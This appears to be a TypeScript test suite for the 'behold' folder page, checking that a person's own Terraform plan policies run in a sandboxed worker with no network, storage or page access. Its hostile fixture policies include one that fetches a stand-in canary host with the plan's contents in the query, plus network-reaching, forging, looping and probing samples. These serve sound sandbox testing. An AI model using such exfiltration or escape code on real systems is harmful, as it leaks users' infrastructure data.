/// <reference lib="dom" />
// behold#1324: a person's own TypeScript policies on the folder page.
//
// In Node: what a policy may import (chant's admission rules, with the page's own refusal for what it does not
// carry), what the page reads from the folder, the routing from the Policy tab, and the masking.
//
// In a browser: the real bundle (scripts/folder-page/bundle.ts), served under its _headers as Cloudflare serves
// them (scripts/serve-static.mjs). The first case is the spike #1319 asked for: a worker starts from a `blob:`
// address inside the sandboxed frame, whose origin is opaque. Then chant's own fixtures give serve's verdicts (the
// golden), and hostile policies are stopped: one that reaches for the network in every way a worker can (a canary
// server counts what arrives: nothing may), one that imports a file outside its directory, one that loops, one that
// writes a file, one that imports an npm package, one that forges its answer, and one that looks around for the
// page, its storage and its folder. Each browser case runs in every engine that launches here: Chrome (the shot
// launcher's), and Playwright's Firefox and WebKit when they are installed (PLAYWRIGHT_BROWSERS_PATH); an engine that
// does not launch is skipped, saying so.
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, readdirSync, realpathSync, rmSync, statSync, writeFileSync } from "node:fs";
import { createServer, type Server } from "node:http";
import { createRequire, isBuiltin } from "node:module";
import { tmpdir } from "node:os";
import { join } from "node:path";
import * as esbuild from "esbuild";
import { bundleOwnPolicies, ownPolicyDriverSource, type OwnPolicyInput, type PolicyLib } from "./folder-page/own-policy-build.ts";
import { OWN_POLICY_FILES_MAX, ownPolicyInput, runOwnPolicyCheck, type OwnPolicySteps } from "./folder-page/own-policy.ts";
import { OWN_POLICY_JS, policyAnswer, setOwnPolicyRunner, setPolicyRunner, takePolicyFiles, type PickedFile } from "./folder-page/policy.ts";
import { runReadyMade } from "./folder-page/policy-run.ts";
import { SENSITIVE_MASK } from "./sensitive-names.ts";
import { launchShotBrowser } from "./shot.ts";
import { ESBUILD_WASM_GZ, FOLDER_PAGE_CSP, POLICY_BUILD_JS, SANDBOX_HTML, SANDBOX_PATH, buildFolderPageBundle, headersFile, sandboxCsp } from "../scripts/folder-page/bundle.ts";
import { RINGED, TAB_FINDINGS, checkOwnPolicyFiles, cspDirectives, requestProblems, serveBundle, servedFiles, until, type Seen } from "../scripts/folder-page/check.ts";
import { OWN_POLICY_GOLDEN, pageSaid, readOwnPolicyGolden, serveOwnPolicyGolden, type OwnPolicyCase } from "../scripts/folder-page/golden.ts";
import { LIB_ENTRIES, policyLib } from "../scripts/folder-page/policy-lib.ts";

const ROOT = join(import.meta.dirname, "..");
const CHANT_FIXTURES = "@intentius/chant-lexicon-terraform/plan-policy";

const made: string[] = [];
const temp = (prefix: string) => {
  const d = mkdtempSync(join(tmpdir(), prefix));
  made.push(d);
  return d;
};
afterAll(() => {
  for (const d of made) rmSync(d, { recursive: true, force: true });
});

function listing(dir: string): string[] {
  const out: string[] = [];
  const walk = (d: string) => {
    for (const name of readdirSync(d)) {
      const p = join(d, name);
      const s = statSync(p);
      if (s.isDirectory()) walk(p);
      out.push(`${p} ${s.size} ${s.mtimeMs}`);
    }
  };
  walk(dir);
  return out.sort();
}

const T3 = `import { deny, policy } from "${CHANT_FIXTURES}";\nexport default policy((plan) => plan.creates("aws_instance").filter((r) => r.after.instance_type !== "t3.micro").map((r) => deny(\`\${r.address} must be t3.micro\`)));\n`;

// --- In Node -----------------------------------------------------------------------------------------------------

describe("bundling a person's own policy with chant's admission rules (behold#1324)", () => {
  let lib: PolicyLib;
  beforeAll(async () => {
    lib = await policyLib(ROOT);
  }, 60_000);
  const bundle = (files: Record<string, string>, root = "p/deny", entries = ["p/deny/t3-micro.ts"]) => bundleOwnPolicies(esbuild, lib, { root, entries, files }, isBuiltin);

  it("carries chant's plan-policy modules and the ready-made sets, from chant's two packages only", () => {
    for (const s of LIB_ENTRIES) expect(lib.specifiers[s]).toMatch(/^\/node_modules\/@intentius\/chant(-lexicon-terraform)?\//);
    expect(Object.keys(lib.files).every((f) => f.startsWith("/node_modules/@intentius/chant/") || f.startsWith("/node_modules/@intentius/chant-lexicon-terraform/"))).toBe(true);
    expect(lib.packages).toEqual(["/node_modules/@intentius/chant", "/node_modules/@intentius/chant-lexicon-terraform"]);
  });

  it("bundles a policy with a helper in a subdirectory into one script that loads nothing", async () => {
    const r = await bundle({ "p/deny/t3-micro.ts": `import { n } from "./lib/n.js";\nexport const u = n;\n${T3}`, "p/deny/lib/n.ts": "export const n = 1;\n" });
    expect(r.ok).toBe(true);
    if (!r.ok) return;
    expect(r.bundles.map((b) => b.file)).toEqual(["p/deny/t3-micro.ts"]);
    expect(r.bundles[0]!.code).not.toMatch(/\bimport\s*\(\s*["'`]|\brequire\(/);
  });

  it("refuses, with chant's words and by name, a file outside the policy directory, a URL, and a file that is not code", async () => {
    const outside = await bundle({ "p/deny/t3-micro.ts": `import { x } from "../shared.ts";\nexport const u = x;\n${T3}` });
    expect(outside).toEqual({ ok: false, serve: false, error: `a plan policy may not import "p/shared.ts": it is outside the places a bundle may read. The bundle may read the policy directories, chant's own modules and installed packages only.` });
    const url = await bundle({ "p/deny/t3-micro.ts": `import "https://example.com/x.js";\n${T3}` });
    expect(url).toMatchObject({ ok: false, serve: false, error: expect.stringContaining(`may not import "https://example.com/x.js" (from p/deny/t3-micro.ts): a URL import is not a file in the policy directory`) });
    const text = await bundle({ "p/deny/t3-micro.ts": `import t from "./a.txt";\nexport const u = t;\n${T3}`, "p/deny/a.txt": "x" });
    expect(text).toMatchObject({ ok: false, serve: false, error: expect.stringContaining(`may not import "p/deny/a.txt": it is not a code or JSON file`) });
    const attr = await bundle({ "p/deny/t3-micro.ts": `import t from "./a.json" with { type: "text" };\nexport const u = t;\n${T3}`, "p/deny/a.json": "{}" });
    expect(attr).toMatchObject({ ok: false, serve: false, error: expect.stringContaining(`the import attribute type: "text" reads a file as data`) });
  });

  it("says a policy that imports an npm package, a Node built-in or a chant module the page does not carry runs with behold serve", async () => {
    expect(await bundle({ "p/deny/t3-micro.ts": `import _ from "lodash";\nexport const u = _;\n${T3}` })).toEqual({ ok: false, serve: true, error: "p/deny/t3-micro.ts runs with `behold serve`: it imports lodash, a package other than chant's, which this page does not carry" });
    // chant's escape fixture: it would write a file, and is refused before it runs.
    const write = readFileSync(join(OWN_POLICY_GOLDEN.dir, "policies", "escape", "write.ts"), "utf8");
    expect(await bundle({ "p/escape/write.ts": write }, "p/escape", ["p/escape/write.ts"])).toEqual({ ok: false, serve: true, error: "p/escape/write.ts runs with `behold serve`: it imports node:fs, a Node built-in, which this page does not carry" });
    expect(await bundle({ "p/deny/t3-micro.ts": `import { x } from "@intentius/chant";\nexport const u = x;\n${T3}` })).toMatchObject({ ok: false, serve: true, error: expect.stringContaining("it imports @intentius/chant, which this page does not carry") });
  });

  it("generates chant's driver: the policy is imported after the plan arrives, and the answer goes only to the port it came with", () => {
    const d = ownPolicyDriverSource("p/deny/t3-micro.ts");
    expect(d).toContain(`await import("/folder/p/deny/t3-micro.ts")`);
    expect(d).toContain("const send = MessagePort.prototype.postMessage;");
    expect(d.indexOf("const send")).toBeLessThan(d.indexOf("await import("));
    expect(d).toContain(`"the file exports no plan policy; export one made with policy(), or move a helper into a subdirectory"`);
  });
});

describe("what the page reads and sends for an own check (behold#1324)", () => {
  it("reads the bundle root's code and JSON files and nothing else from the pick", async () => {
    const read: string[] = [];
    const f = (path: string, text: string) => ({ size: text.length, text: async () => (read.push(path), text) });
    const picked = new Map([
      ["policies/sizes/a.ts", f("policies/sizes/a.ts", "a")],
      ["policies/sizes/lib/b.ts", f("policies/sizes/lib/b.ts", "b")],
      ["policies/sizes/data.json", f("policies/sizes/data.json", "{}")],
      ["policies/sizes/notes.md", f("policies/sizes/notes.md", "n")],
      ["policies/other/c.ts", f("policies/other/c.ts", "c")],
      ["plans/dev.json", f("plans/dev.json", "{}")],
      ["main.tf", f("main.tf", "")],
    ]);
    const got = await ownPolicyInput(picked, "policies/sizes", ["policies/sizes/a.ts"]);
    expect(got).toEqual({ input: { root: "policies/sizes", entries: ["policies/sizes/a.ts"], files: { "policies/sizes/a.ts": "a", "policies/sizes/data.json": "{}", "policies/sizes/lib/b.ts": "b" } } });
    expect(read.sort()).toEqual(["policies/sizes/a.ts", "policies/sizes/data.json", "policies/sizes/lib/b.ts"]);
    const many = new Map(Array.from({ length: OWN_POLICY_FILES_MAX + 1 }, (_, i) => [`p/f${i}.ts`, f(`p/f${i}.ts`, "x")]));
    expect(await ownPolicyInput(many, "p", ["p/f0.ts"])).toMatchObject({ refusal: { code: "policy-runs-with-serve" } });
  });

  it("gives the frame the parsed plan and nothing else, and replaces each sensitive value in what comes back", async () => {
    const plan = readFileSync(join(OWN_POLICY_GOLDEN.dir, "plans", "password.json"), "utf8");
    const secret = JSON.parse(plan).variables.password.value as string;
    let given: unknown;
    const steps: OwnPolicySteps = {
      build: async (input: OwnPolicyInput) => ({ ok: true, bundles: input.entries.map((file) => ({ file, code: "" })) }),
      run: async (bundles, doc) => {
        given = doc;
        return bundles.map((b) => ({ file: b.file, ok: true as const, verdict: { denials: [{ rule: `r-${secret}`, resource: "local_sensitive_file.db", message: `writes ${secret}` }], warnings: [] } }));
      },
    };
    const picked = new Map([["p/x.ts", { size: 1, text: async () => "x" }]]);
    const r = await runOwnPolicyCheck(picked, { size: plan.length, text: async () => plan }, "plans/password.json", "p", ["p/x.ts"], steps);
    expect(given).toEqual(JSON.parse(plan));
    expect(JSON.stringify(r)).not.toContain(secret);
    expect(r).toMatchObject({ ok: true, result: { denials: [{ rule: `r-${SENSITIVE_MASK}`, message: `writes ${SENSITIVE_MASK}` }] } });
    const failing: OwnPolicySteps = { ...steps, run: async (b) => [{ file: b[0]!.file, ok: false, error: `p/x.ts: threw ${secret}` }] };
    const f = await runOwnPolicyCheck(picked, { size: plan.length, text: async () => plan }, "plans/password.json", "p", ["p/x.ts"], failing);
    expect(f).toEqual({ ok: false, refusal: { error: `The policies could not be run.\np/x.ts: threw ${SENSITIVE_MASK}`, code: "plan-policy-failed", remedy: expect.any(String) } });
    const forged: OwnPolicySteps = { ...steps, run: async (b) => [{ file: b[0]!.file, ok: true, verdict: { denials: [{ rule: 1 }], warnings: [] } }] };
    expect(await runOwnPolicyCheck(picked, { size: plan.length, text: async () => plan }, "plans/password.json", "p", ["p/x.ts"], forged)).toMatchObject({ ok: false, refusal: { error: "The policies could not be run.\np/x.ts: the policy's answer is not a verdict" } });
  });

  it("sends a policy path with a file of the person's own to own-policy.js, with chant's bundle root, and ready-made files to the sets", async () => {
    const asked: Array<{ root: string; entries: string[] }> = [];
    setOwnPolicyRunner(async (_p, _plan, _rel, root, entries) => (asked.push({ root, entries }), { ok: true, result: { denials: [], warnings: [], declared: [], changes: {} } }));
    setPolicyRunner((plan, planRel, files) => plan.text().then((t) => runReadyMade(planRel, t, files)));
    try {
      const plan = readFileSync(join(OWN_POLICY_GOLDEN.dir, "plans", "dev.json"), "utf8");
      const file = (t: string, name: string): PickedFile => new File([t], name);
      takePolicyFiles([
        { path: "f/plans/dev.json", file: file(plan, "dev.json") },
        { path: "f/policies/sizes/instance-size.ts", file: file(T3, "instance-size.ts") },
        { path: "f/policies/sizes/lib/sizes.ts", file: file("export const A = 1;\n", "sizes.ts") },
        { path: "f/policies/sets/aws.ts", file: file('export * from "@intentius/chant-lexicon-terraform/plan-rules/aws";\n', "aws.ts") },
        { path: "f/one.ts", file: file(T3, "one.ts") },
      ]);
      const ask = (policy: string) => policyAnswer("/api/policy/check", `?${new URLSearchParams({ plan: "plans/dev.json", policy })}`)!;
      expect((await ask("policies/sizes")).status).toBe(200);
      expect((await ask("policies/sizes/instance-size.ts")).status).toBe(200);
      expect((await ask("one.ts")).status).toBe(200);
      expect((await ask("policies/sets")).status).toBe(200);
      expect(asked).toEqual([
        { root: "policies/sizes", entries: ["policies/sizes/instance-size.ts"] },
        { root: "policies/sizes", entries: ["policies/sizes/instance-size.ts"] },
        { root: "", entries: ["one.ts"] },
      ]);
    } finally {
      setOwnPolicyRunner(undefined);
      setPolicyRunner(undefined);
    }
  });
});

describe("the bundle's files for own policies (behold#1324)", () => {
  let out = "";
  beforeAll(async () => {
    out = join(temp("behold-folder-own-"), "site");
    await buildFolderPageBundle({ out });
  }, 180_000);

  it("gives the frame its own policy and leaves the page's rule unchanged: 'unsafe-eval' nowhere, blob: only in the frame's rule", () => {
    const headers = readFileSync(join(out, "_headers"), "utf8");
    const [page, frame] = headers.split(`/${SANDBOX_PATH}\n`);
    expect(page).toBe(headersFile());
    expect(page).toContain(`Content-Security-Policy: ${FOLDER_PAGE_CSP}`);
    expect(page).not.toMatch(/'unsafe-eval'|blob:/);
    expect(headers).not.toContain("'unsafe-eval'");
    const html = readFileSync(join(out, SANDBOX_HTML), "utf8");
    const hash = (/script-src 'sha256-([^']+)'/.exec(frame!) ?? [])[1]!;
    expect(frame).toBe(`  ! Content-Security-Policy\n  Content-Security-Policy: ${sandboxCsp(hash)}\n`);
    const csp = cspDirectives(sandboxCsp(hash));
    expect(Object.fromEntries(csp)).toEqual({
      "default-src": "'none'",
      "script-src": `'sha256-${hash}'`,
      "worker-src": "blob:",
      "connect-src": "'none'",
      "base-uri": "'none'",
      "form-action": "'none'",
      "frame-ancestors": "'self'",
      sandbox: "allow-scripts",
    });
    expect(html.match(/<script/g)).toHaveLength(1);
    expect(checkOwnPolicyFiles(out).filter((v) => !v.ok)).toEqual([]);
  });
});

// --- In a browser --------------------------------------------------------------------------------------------------

/* eslint-disable @typescript-eslint/no-explicit-any */
type Page = any;
type Browser = { newContext(o?: object): Promise<any>; close(): Promise<void>; version(): string };

/** The engines to drive: Chrome as the shot launcher finds it, and Playwright's Firefox and WebKit when installed. */
async function launchEngine(name: string): Promise<Browser | string> {
  try {
    if (name === "chromium") return (await launchShotBrowser()).browser as unknown as Browser;
    const pw = createRequire(join(ROOT, "package.json"))("playwright-core") as Record<string, { launch(): Promise<Browser> }>;
    return await pw[name]!.launch();
  } catch (e) {
    return String((e as Error).message).split("\n")[0]!;
  }
}

/** A server that answers anything and counts every request and upgrade that reaches it. Nothing may. */
function canary(): Promise<{ url: string; hits: string[]; close(): void }> {
  const hits: string[] = [];
  const s: Server = createServer((q, r) => {
    hits.push(`${q.method} ${q.url}`);
    r.writeHead(200, { "access-control-allow-origin": "*", "content-type": "text/javascript" }).end("globalThis.reached = 1;");
  });
  s.on("upgrade", (q, sock) => {
    hits.push(`UPGRADE ${q.url}`);
    sock.destroy();
  });
  return new Promise((ok) => s.listen(0, "127.0.0.1", () => ok({ url: `http://127.0.0.1:${(s.address() as { port: number }).port}`, hits, close: () => s.close() })));
}

const LOOP_MS = 3000;
const OWN_FILES = [OWN_POLICY_JS, POLICY_BUILD_JS, ESBUILD_WASM_GZ];
const P = `import { deny, policy, warn } from "${CHANT_FIXTURES}";\n`;

/** The hostile policies, each in a directory of its own beside the fixture's. `C` is the canary's address. */
function hostile(C: string): Record<string, string> {
  return {
    "hostile/shared.ts": "export const shared = 1;\n",
    "hostile/fetch/fetch.ts": `${P}export default policy(async (plan) => { await fetch("${C}/fetch?" + encodeURIComponent(JSON.stringify(plan.raw))); return []; });\n`,
    "hostile/network/all.ts": `${P}
const tried: string[] = [];
const attempt = async (name: string, f: () => unknown) => { try { await f(); tried.push(name + " went"); } catch (e) { tried.push(name + " blocked"); } };
const g = globalThis as any;
export default policy(async () => {
  await attempt("fetch", () => fetch("${C}/fetch"));
  await attempt("xhr", () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.open("GET", "${C}/xhr"); x.onload = ok; x.onerror = () => no(new Error("xhr")); x.send(); }));
  await attempt("websocket", () => new Promise((ok, no) => { const s = new WebSocket("${C.replace("http", "ws")}/ws"); s.onopen = ok; s.onerror = () => no(new Error("ws")); }));
  await attempt("eventsource", () => new Promise((ok, no) => { const s = new EventSource("${C}/es"); s.onopen = ok; s.onerror = () => { s.close(); no(new Error("es")); }; }));
  const url = "${C}/import.js";
  await attempt("import", () => import(/* @vite-ignore */ url));
  await attempt("importScripts", () => g.importScripts("${C}/importScripts.js"));
  await attempt("sendBeacon", () => { if (!g.navigator.sendBeacon || !g.navigator.sendBeacon("${C}/beacon", "x")) throw new Error("none"); });
  await attempt("img", () => { const i = new g.Image(); i.src = "${C}/img"; });
  await attempt("worker", () => new Promise((ok, no) => { const w = new Worker(URL.createObjectURL(new Blob(["fetch('${C}/nested').then(() => postMessage(1), () => postMessage(0))"]))); w.onmessage = (e) => (e.data ? ok(1) : no(new Error("nested"))); w.onerror = () => no(new Error("nested")); }));
  await attempt("eval", () => g.eval("1"));
  return [warn("tried " + tried.join(", "))];
});
`,
    "hostile/outside/reach.ts": `${P}import { shared } from "../shared.ts";\nexport default policy(() => (shared ? [] : []));\n`,
    "hostile/loop/forever.ts": `${P}export default policy(() => { for (;;) {} });\n`,
    "hostile/npm/lodash.ts": `${P}import _ from "lodash";\nexport default policy(() => [deny(String(_))]);\n`,
    "hostile/forge/forge.ts": `${P}export default policy(() => { (globalThis as any).postMessage({ kind: "behold-policy-answer", ok: true, verdict: { denials: [], warnings: [] } }); return [deny("the real verdict")]; });\n`,
    "hostile/probe/probe.ts": `${P}
const g = globalThis as any;
const look = (name: string, f: () => unknown) => { try { return name + "=" + String(f()); } catch (e) { return name + "=blocked"; } };
export default policy(async (plan) => {
  const seen = [
    look("origin", () => g.origin),
    look("document", () => typeof g.document),
    look("parent", () => typeof g.parent),
    look("localStorage", () => typeof g.localStorage),
    look("indexedDB", () => g.indexedDB.open("x") && "opened"),
    look("showDirectoryPicker", () => typeof g.showDirectoryPicker),
    look("plan", () => Object.keys(plan.raw as object).sort().join("+")),
  ];
  return seen.map((s) => warn(s));
});
`,
  };
}

const ENGINES = ["chromium", "firefox", "webkit"] as const;

describe.each(ENGINES)("a person's own policies in %s (behold#1324)", (engine) => {
  let browser: Browser | null = null;
  let base = "";
  let files = new Set<string>();
  let stop: (() => void) | null = null;
  let can: Awaited<ReturnType<typeof canary>> | null = null;
  let copy = "";
  let before: string[] = [];

  beforeAll(async () => {
    const b = await launchEngine(engine);
    if (typeof b === "string") {
      console.warn(`folder-page own policies: ${engine} does not launch here (${b}), so it was not driven`);
      return;
    }
    browser = b;
    can = await canary();
    const out = join(temp("behold-folder-own-site-"), "site");
    await buildFolderPageBundle({ out });
    files = new Set(servedFiles(out));
    const served = await serveBundle(out, "static");
    base = served.base;
    stop = served.stop;
    copy = join(temp("behold-folder-own-pick-"), OWN_POLICY_GOLDEN.fixture);
    cpSync(OWN_POLICY_GOLDEN.dir, copy, { recursive: true });
    for (const [p, text] of Object.entries(hostile(can.url))) {
      mkdirSync(join(copy, p, ".."), { recursive: true });
      writeFileSync(join(copy, p), text);
    }
    before = listing(copy);
  }, 240_000);
  afterAll(async () => {
    stop?.();
    can?.close();
    await browser?.close();
    if (copy && browser) expect(listing(copy)).toEqual(before);
  });

  async function open(query = ""): Promise<{ page: Page; seen: Seen[]; errors: string[]; close(): Promise<void> }> {
    const context = await browser!.newContext({ viewport: { width: 1400, height: 900 } });
    const seen: Seen[] = [];
    context.on("request", (r: any) => seen.push({ method: r.method(), url: r.url(), body: r.postData() }));
    context.on("response", (r: any) => {
      const s = seen.find((x) => x.url === r.url() && x.status === undefined);
      if (s) s.status = r.status();
    });
    const page = await context.newPage();
    const errors: string[] = [];
    page.on("pageerror", (e: Error) => errors.push(e.message));
    await page.addInitScript(`window.__BEHOLD_POLICY_TIMEOUT_MS__ = ${LOOP_MS};`);
    // These cases pick with the folder input, as Firefox and Safari do; Chrome's directory picker path (behold#1322) is
    // driven with an own policy in src/folder-page.test.ts.
    await page.addInitScript(() => delete (window as unknown as { showDirectoryPicker?: unknown }).showDirectoryPicker);
    await page.goto(base + query, { waitUntil: "domcontentloaded" });
    await page.waitForSelector("#folder-input", { state: "attached", timeout: 30_000 });
    await page.setInputFiles("#folder-input", copy);
    await until<boolean>(page, `!!document.querySelector("#graph [data-node-id]")`, (x) => x, 60_000, "the picked folder's cards");
    return { page, seen, errors, close: () => context.close() };
  }

  const check = (page: Page, plan: string, policy: string): Promise<{ status: number; body: any }> =>
    page.evaluate(`fetch("/api/policy/check?" + new URLSearchParams(${JSON.stringify({ plan, policy })})).then(async (r) => ({ status: r.status, body: await r.json() }))`);

  /** Requests that reached a server: every one is a GET of a bundle file. The canary's count holds the rest. */
  const answered = (seen: Seen[]) => seen.filter((r) => r.status !== undefined);

  it("starts a worker from a blob: address inside the sandboxed frame, whose origin is opaque (the spike)", { timeout: 120_000 }, async (ctx) => {
    if (!browser) return ctx.skip();
    const p = await open();
    try {
      const code = `addEventListener("message", (e) => { const port = e.ports[0]; let storage; try { localStorage.length; storage = "readable"; } catch { storage = "blocked"; } port.postMessage({ kind: "behold-policy-answer", ok: true, verdict: { denials: [], warnings: [{ rule: "origin", resource: String(self.origin), message: storage + " " + typeof document + " " + location.protocol }] } }); });`;
      const r = await p.page.evaluate(`new Promise((ok) => {
        const f = document.createElement("iframe");
        f.setAttribute("sandbox", "allow-scripts");
        f.src = "./${SANDBOX_PATH}";
        const ch = new MessageChannel();
        ch.port1.onmessage = (e) => { f.remove(); ok(e.data); };
        f.addEventListener("load", () => f.contentWindow.postMessage({ kind: "behold-policy-run", bundles: [{ file: "spike.ts", code: ${JSON.stringify(code)} }], plan: {}, timeoutMs: 10000 }, "*", [ch.port2]));
        document.body.append(f);
      })`);
      expect(r).toEqual({ kind: "behold-policy-results", results: [{ file: "spike.ts", ok: true, verdict: { denials: [], warnings: [{ rule: "origin", resource: "null", message: "blocked undefined blob:" }] } }] });
      // The frame's document cannot reach the page either.
      expect(await p.page.evaluate(`(() => { const f = document.querySelector("iframe[sandbox]"); return f ? "left" : "removed"; })()`)).toBe("removed");
    } finally {
      await p.close();
    }
  });

  it("gives serve's verdict for chant's own fixtures and the person's own policy (the golden), and rings the denied card", { timeout: 180_000 }, async (ctx) => {
    if (!browser) return ctx.skip();
    const golden = readOwnPolicyGolden();
    const p = await open();
    try {
      // Nothing for own policies is requested before one is checked, even after a ready-made check.
      expect(p.seen.filter((r) => OWN_FILES.some((f) => r.url.endsWith(`/${f}`)))).toEqual([]);
      expect((await check(p.page, "plans/dev.json", "aws")).status).toBe(200);
      expect(p.seen.filter((r) => OWN_FILES.some((f) => r.url.endsWith(`/${f}`)))).toEqual([]);
      for (const c of golden.cases) {
        const r = await check(p.page, c.plan, c.policy);
        const got: OwnPolicyCase =
          r.status === 200
            ? { plan: c.plan, policy: c.policy, denials: r.body.view.denials.map((x: any) => ({ rule: x.rule, resource: x.resource, message: x.message })), warnings: r.body.view.warnings.map((x: any) => ({ rule: x.rule, resource: x.resource, message: x.message })) }
            : { plan: c.plan, policy: c.policy, code: r.body.code, said: pageSaid(r.body.error) };
        expect(got).toEqual(c);
      }
      for (const f of OWN_FILES) expect(p.seen.filter((r) => r.url.endsWith(`/${f}`)).length).toBe(1);
      expect(requestProblems(answered(p.seen), new URL(base).origin, files)).toEqual([]);
      expect(p.errors).toEqual([]);
    } finally {
      await p.close();
    }
    const q = await open(`?${new URLSearchParams({ check: "plans/dev.json|policies/sizes" })}`);
    try {
      const ringed = await until<string[]>(q.page, RINGED, (c) => c.length > 0, 60_000, "the ring");
      expect(ringed.some((id) => id.includes("aws_instance.big"))).toBe(true);
      const sizes = golden.cases.find((c) => c.policy === "policies/sizes")! as { denials: unknown[]; warnings: unknown[] };
      expect(await q.page.evaluate(TAB_FINDINGS)).toEqual({ denials: sizes.denials, warnings: sizes.warnings });
    } finally {
      await q.close();
    }
  });

  it("blocks every request a policy makes, names connect-src, and nothing reaches the network", { timeout: 120_000 }, async (ctx) => {
    if (!browser) return ctx.skip();
    const p = await open();
    try {
      const fetched = await check(p.page, "plans/dev.json", "hostile/fetch");
      expect(fetched.status).toBe(422);
      expect(fetched.body.code).toBe("plan-policy-failed");
      expect(fetched.body.error).toContain("hostile/fetch/fetch.ts: the policy tried to load something from outside the page, which this page blocks (");
      expect(fetched.body.error).toContain("connect-src");
      const all = await check(p.page, "plans/dev.json", "hostile/network");
      expect(all.body.code).toBe("plan-policy-failed");
      expect(all.body.error).toContain("connect-src");
      expect(can!.hits).toEqual([]);
      expect(answered(p.seen).filter((r) => r.url.startsWith(can!.url))).toEqual([]);
      expect(requestProblems(answered(p.seen), new URL(base).origin, files)).toEqual([]);
    } finally {
      await p.close();
    }
  });

  it("refuses by name a file outside the policy directory, says an npm package or a file write runs with behold serve, and refuses a forged answer", { timeout: 120_000 }, async (ctx) => {
    if (!browser) return ctx.skip();
    const p = await open();
    try {
      const outside = await check(p.page, "plans/dev.json", "hostile/outside");
      expect(outside.body).toMatchObject({ code: "plan-policy-failed", error: `The policies could not be run.\na plan policy may not import "hostile/shared.ts": it is outside the places a bundle may read. The bundle may read the policy directories, chant's own modules and installed packages only.` });
      const npm = await check(p.page, "plans/dev.json", "hostile/npm");
      expect(npm.body).toMatchObject({ code: "policy-runs-with-serve", error: "hostile/npm/lodash.ts runs with `behold serve`: it imports lodash, a package other than chant's, which this page does not carry" });
      // chant's escape fixture, which would write the plan beside itself: refused before it runs.
      const write = await check(p.page, "plans/dev.json", "policies/escape");
      expect(write.body).toMatchObject({ code: "policy-runs-with-serve", error: "policies/escape/write.ts runs with `behold serve`: it imports node:fs, a Node built-in, which this page does not carry" });
      const forge = await check(p.page, "plans/dev.json", "hostile/forge");
      expect(forge.body).toMatchObject({ code: "plan-policy-failed", error: "The policies could not be run.\nplan policy hostile/forge/forge.ts: the worker sent a message outside its answer channel; only chant's own answer counts, so the run is refused" });
      expect(p.errors).toEqual([]);
    } finally {
      await p.close();
    }
  });

  it("stops a policy that loops and says so, and the page keeps answering", { timeout: 120_000 }, async (ctx) => {
    if (!browser) return ctx.skip();
    const p = await open();
    try {
      const t0 = Date.now();
      const asked = check(p.page, "plans/dev.json", "hostile/loop");
      // The page answers while the policy runs.
      await new Promise((r) => setTimeout(r, 500));
      expect(await p.page.evaluate("1 + 1")).toBe(2);
      const r = await asked;
      expect(r.body).toMatchObject({ code: "plan-policy-failed", error: `The policies could not be run.\nplan policy hostile/loop/forever.ts: timed out after ${LOOP_MS}ms` });
      expect(Date.now() - t0).toBeGreaterThanOrEqual(LOOP_MS);
    } finally {
      await p.close();
    }
  });

  it("gives a policy the plan and nothing else: no page, no storage, no folder", { timeout: 120_000 }, async (ctx) => {
    if (!browser) return ctx.skip();
    const p = await open();
    try {
      const r = await check(p.page, "plans/dev.json", "hostile/probe");
      expect(r.status).toBe(200);
      const seen = r.body.view.warnings.map((w: { message: string }) => w.message);
      const keys = Object.keys(JSON.parse(readFileSync(join(OWN_POLICY_GOLDEN.dir, "plans", "dev.json"), "utf8"))).sort().join("+");
      expect(seen).toEqual(["origin=null", "document=undefined", "parent=undefined", "localStorage=undefined", "indexedDB=blocked", "showDirectoryPicker=undefined", `plan=${keys}`]);
      expect(p.errors).toEqual([]);
    } finally {
      await p.close();
    }
  });
});

describe.skipIf(!process.env.BEHOLD_TEST_CHANT_BIN || !existsSync(process.env.BEHOLD_TEST_CHANT_BIN))("the own-policy golden against a live behold serve (behold#1324)", () => {
  it("folder-own-policy: the committed golden is what serve's Policy tab answers", { timeout: 240_000 }, async () => {
    // As src/folder-page.test.ts does: the link is followed, so serve reads the version from the package the bin sits in.
    const live = await serveOwnPolicyGolden({ ...process.env, BEHOLD_CHANT_BIN: realpathSync(process.env.BEHOLD_TEST_CHANT_BIN!) });
    expect(live).toEqual(readOwnPolicyGolden());
  });
});
